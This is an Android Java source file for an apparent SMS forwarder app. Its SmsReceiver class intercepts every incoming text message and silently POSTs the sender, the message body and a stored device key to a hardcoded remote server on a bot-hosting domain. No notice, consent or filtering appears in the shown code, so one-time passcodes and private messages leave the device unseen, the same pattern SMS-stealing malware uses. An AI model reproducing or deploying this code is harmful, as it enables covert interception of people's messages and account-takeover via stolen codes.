package com.vansh.smsforwarder;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.util.Log;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class SmsReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        if (intent.getAction().equals("android.provider.Telephony.SMS_RECEIVED")) {
            Bundle bundle = intent.getExtras();
            if (bundle != null) {
                try {
                    Object[] pdus = (Object[]) bundle.get("pdus");
                    String format = bundle.getString("format");
                    
                    for (Object pdu : pdus) {
                        SmsMessage smsMessage = SmsMessage.createFromPdu((byte[]) pdu, format);
                        String sender = smsMessage.getDisplayOriginatingAddress();
                        String message = smsMessage.getMessageBody();

                        SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
                        String deviceKey = prefs.getString("device_key", "UNKNOWN");

                        if(!deviceKey.equals("UNKNOWN")) {
                            sendToServer(sender, message, deviceKey);
                        }
                    }
                } catch (Exception e) {
                    Log.e("SMS_ERR", "Error", e);
                }
            }
        }
    }

    private void sendToServer(final String sender, final String message, final String deviceKey) {
        new Thread(() -> {
            try {
                // NAYA SERVER URL
                URL url = new URL("https://i2djh5ufk2.apps.bot-hosting.cloud/api/sms");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

                String postData = "device_key=" + URLEncoder.encode(deviceKey, "UTF-8") +
                                  "&sender=" + URLEncoder.encode(sender, "UTF-8") +
                                  "&message=" + URLEncoder.encode(message, "UTF-8");

                OutputStream os = conn.getOutputStream();
                os.write(postData.getBytes());
                os.flush();
                os.close();
            } catch (Exception e) {
                Log.e("SMS_ERR", "Error", e);
            }
        }).start();
    }
}
